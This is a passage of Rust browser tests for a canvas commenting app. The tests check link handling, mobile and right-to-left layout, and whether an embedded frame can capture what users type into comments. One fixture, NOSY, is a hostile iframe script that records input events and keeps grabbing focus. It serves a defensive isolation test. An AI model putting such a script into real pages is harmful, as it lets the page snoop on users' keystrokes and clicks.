        "document.querySelector('.talk').innerText.includes('The other one')",
    );
    assert!(browser.is_marked());
    browser.press(ESCAPE);
    open();
    // Our script leaves the click to the browser. It would get there too by asking for it first, which only the policy stops.
    browser.run("addEventListener('click', (event) => { window.taken = event.defaultPrevented; event.preventDefault(); }, { once: true })");
    browser.click(".talk .comment .markdown a:last-of-type");
    assert_eq!(browser.see("window.taken"), false);
    // Not into another tab, where this could not see it.
    browser.run(
        "document.querySelectorAll('.talk .comment .markdown a')[1].removeAttribute('target')",
    );
    browser.click(".talk .comment .markdown a:last-of-type");
    browser.wait(
        "the other host",
        &format!("location.host === '{}'", elsewhere.address),
    );
    let asked = format!("GET {path} HTTP/1.1");
    assert!(elsewhere.heard().iter().any(|line| line.contains(&asked)));
}

/// A time, as the database has it.
fn archive_time() -> i64 {
    feedme::time::Timestamp::now().0
}

/// It hears whatever is typed or clicked in it, and asks for the keyboard all the time.
const NOSY: &str = "<title>nosy</title><body style='margin:0;height:100vh'><input id=i><script>
    window.got = [];
    for (const type of ['pointerdown', 'pointerup', 'pointermove', 'mousedown', 'mousemove', 'click', 'keydown', 'input', 'touchstart', 'wheel', 'focus'])
      addEventListener(type, (event) => got.push(type), true);
    setInterval(() => { i.focus(); focus(); }, 30);
    </script>";

#[test]
#[ignore = "needs ChromeDriver"]
fn a_hostile_frame_gets_nothing_of_a_comment() {
    let site = Site::new();
    let slug = site.canvas("Hostile");
    let frame = site.frame(&slug, "Nosy", NOSY);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("Nosy");
    browser.wait_inside("Nosy", "window.got");
    let nothing = json!([]);
    browser.choose_point(".canvas-tools [data-act=comment]");
    browser.drag(
        browser.point("Nosy", 0.1, 0.1),
        browser.point("Nosy", 0.3, 0.3),
    );
    browser.click_at(browser.point("Nosy", 0.5, 0.5));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "a secret");
    browser.send();
    assert_eq!(browser.inside("Nosy", "got"), nothing);

    // One that has the mouse and the keyboard, all of the window, loses them as soon as somebody comments.
    browser.press(ESCAPE);
    browser.press(ESCAPE);
    browser.run("box('Nosy').querySelector('[data-act=fill]').click()");
    browser.wait("the window", "document.querySelector('.frame[popover]')");
    browser.click_at(browser.point("Nosy", 0.3, 0.3));
    assert_ne!(browser.inside("Nosy", "got"), nothing);
    browser.choose_point(".frame[popover] [data-act=comment]");
    browser.inside("Nosy", "got.length = 0");
    browser.click_at(browser.point("Nosy", 0.6, 0.6));
    browser.wait("the form", WRITING);
    for key in ["s", "e", "c", "r", "e", "t"] {
        browser.press(key);
        std::thread::sleep(Duration::from_millis(40));
    }
    assert_eq!(browser.see("document.activeElement.value"), "secret");
    // Beside the panel, on the frame: the panel is over, and only then is the frame somebody's again.
    assert_eq!(browser.inside("Nosy", "got"), nothing);
    browser.send();
    assert_eq!(browser.inside("Nosy", "got"), nothing);
    let bodies: Vec<Value> = site
        .said(&frame)
        .iter()
        .map(|said| said["body"].clone())
        .collect();
    assert_eq!(bodies, ["a secret", "secret"]);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn comments_fit_a_phone_and_read_from_right_to_left() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    // At every edge.
    for (x, y) in [(0.0, 0.0), (1.0, 0.0), (0.0, 1.0), (1.0, 1.0), (0.5, 0.95)] {
        site.say(&frame, json!({"body": "x".repeat(300), "x": x, "y": y}));
    }
    let browser = Browser::of(&site);
    browser.width(360);
    let wide = "document.documentElement.scrollWidth > innerWidth";
    for language in ["en", "ar-XB"] {
        let headers = json!({"headers": {"Accept-Language": language}});
        browser.chrome("Network.setExtraHTTPHeaders", headers);
        for page in [format!("canvases/{slug}"), format!("frames/{frame}")] {
            browser.follow(&site.url(&format!("/w/casa/{page}")));
            browser.wait(
                "the pins",
                "document.querySelectorAll('.frame-marks .pin').length === 5",
            );
            assert!(!browser.holds(wide), "{page} in {language}");
            // The lowest one opens, and is not under what it opens.
            browser.click(".frame-marks .pin:last-child");
            browser.wait("the thread", "document.querySelector('.talk .comment')");
            browser.wait(
                "the pin in sight",
                "(() => { const r = document.querySelector('.pin.now').getBoundingClientRect(), t = document.querySelector('.talk').getBoundingClientRect();
                  return r.top >= 0 && r.bottom <= t.top && t.left === 0 && t.right === document.documentElement.clientWidth && t.bottom === innerHeight; })()",
            );
            assert!(!browser.holds(wide), "{page} in {language}");
            browser.press(ESCAPE);
        }
    }
}
